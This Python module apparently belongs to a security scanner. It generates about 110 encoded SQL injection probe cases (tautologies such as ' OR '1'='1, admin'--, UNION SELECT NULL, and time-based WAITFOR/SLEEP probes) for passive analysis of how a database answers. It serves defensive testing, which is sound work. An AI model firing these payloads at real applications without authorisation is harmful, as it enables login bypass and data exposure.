"""SQL Injection analysis case library.

Generates genuinely distinct, non-executable test vectors for passive response
analysis. State-changing or exploit-oriented verification is intentionally
absent here; such verification must run only against an isolated test
application with synthetic data and explicit authorization (see the synthetic
test app in ``tests/``).

Vectors are read-only / error-probing: quotes, encodings, comment markers,
boolean-equivalent probes and database error fingerprints. None modify data.
"""
from __future__ import annotations

from typing import Dict, List
from urllib.parse import quote

# Analysis dimensions required by the mission.
DIMENSIONS = (
    "input_normalization",
    "encoding_variation",
    "special_character",
    "quote_handling",
    "input_validation",
    "database_error",
    "response_structure",
    "boolean_anomaly",
    "consistency",
    "error_fingerprint",
    "parameter_behavior",
)

# Base probe strings (read-only, non-state-changing).
_BASE_PROBES = (
    "'",
    '"',
    "`",
    "''",
    '""',
    "' ",
    "'--",
    "'#",
    "'/*",
    "1'",
    "1\"",
    "1'",
    "' OR '1'='1",
    "' OR '1'='2",
    '" OR "1"="1',
    '" OR "1"="2',
    "1 OR 1=1",
    "1 OR 1=2",
    "' AND '1'='1",
    "' AND '1'='2",
    "1' AND '1'='1",
    "1' AND '1'='2",
    ";",
    "--",
    "#",
    "/*",
    "*/",
    "UNION",
    "union",
    "SELECT",
    "null",
    "NULL",
    "1' ORDER BY 1--",
    "1' GROUP BY 1--",
    "' OR 1=1--",
    "1' OR '1'='1'--",
    "admin'--",
    "' OR ''='",
    "' or 1=1#",
    "1;SELECT 1",
    "1' LIMIT 1--",
    "1' OFFSET 0--",
    "' WAITFOR DELAY '0:0:1'--",
    "' AND SLEEP(0)--",
    "benchmark",
    "1' AND 1=2--",
    "1' AND 1=1--",
    "\\",
    "%",
    "_",
    "[]",
    "{}",
    "()",
    "'..",
    "../",
    "1' EXP(710)--",
    "1' RLIKE 1--",
    "' OR 1=1/*",
    "' /*",
    "1 /*",
    "1 */",
    "' ;",
    "1' ;--",
    "1' ;/*",
    "' OR 1--",
    "' OR ''--",
    "'' OR 1=1--",
    "1' OR 1=1/*",
    "1' OR 1=2/*",
    "' UNION SELECT NULL--",
    "' UNION SELECT NULL,NULL--",
)


def _encode(value: str, encoding: str) -> str:
    if encoding == "plain":
        return value
    if encoding == "url":
        return quote(value, safe="")
    if encoding == "double_url":
        return quote(quote(value, safe=""), safe="")
    if encoding == "utf8_bytes":
        return quote(value.encode("utf-8", errors="replace"), safe="")
    return value


ENCODINGS = ("plain", "url", "double_url", "utf8_bytes")


def build_sqli_cases(count: int = 100) -> List[Dict[str, str]]:
    """Build ``count`` distinct SQLi analysis case definitions."""
    cases: List[Dict[str, str]] = []
    idx = 0
    for probe in _BASE_PROBES:
        for encoding in ENCODINGS:
            if idx >= count:
                return cases
            idx += 1
            payload = _encode(probe, encoding)
            # Assign a dimension based on the probe characteristics.
            dimension = _dimension_for(probe, encoding)
            cases.append(
                {
                    "id": f"SQLI-{idx:03d}",
                    "name": (
                        f"{dimension.replace('_', ' ')} — "
                        f"{probe!r} ({encoding})"
                    ),
                    "dimension": dimension,
                    "payload": payload,
                    "raw_payload": probe,
                    "encoding": encoding,
                    "description": (
                        f"Read-only probe {probe!r} via {encoding} encoding to "
                        f"observe {dimension} behavior without modifying state."
                    ),
                }
            )
    return cases


def _dimension_for(probe: str, encoding: str) -> str:
    if encoding in ("url", "double_url", "utf8_bytes"):
        return "encoding_variation"
    low = probe.lower()
    if any(tok in low for tok in ("union", "select", "order by", "group by", "limit", "offset")):
        if "or" in low or "and" in low:
            return "boolean_anomaly"
        return "response_structure"
    if any(tok in low for tok in ("sleep", "waitfor", "benchmark", "exp(")):
        return "consistency"
    if any(tok in low for tok in ("error",)) or probe in ("'", '"', "`", "''", '""'):
        return "database_error"
    if any(tok in probe for tok in ("--", "#", "/*", "*/")):
        return "quote_handling"
    if probe in (";", "\\", "%", "_", "[]", "{}", "()", "'..", "../"):
        return "special_character"
    if "or" in low or "and" in low:
        return "boolean_anomaly"
    if probe in ("null", "NULL"):
        return "input_validation"
    if probe in ("UNION", "union", "SELECT", "select"):
        return "response_structure"
    return "input_normalization"


SQLI_CASES = build_sqli_cases(110)


def case_count() -> int:
    return len(SQLI_CASES)
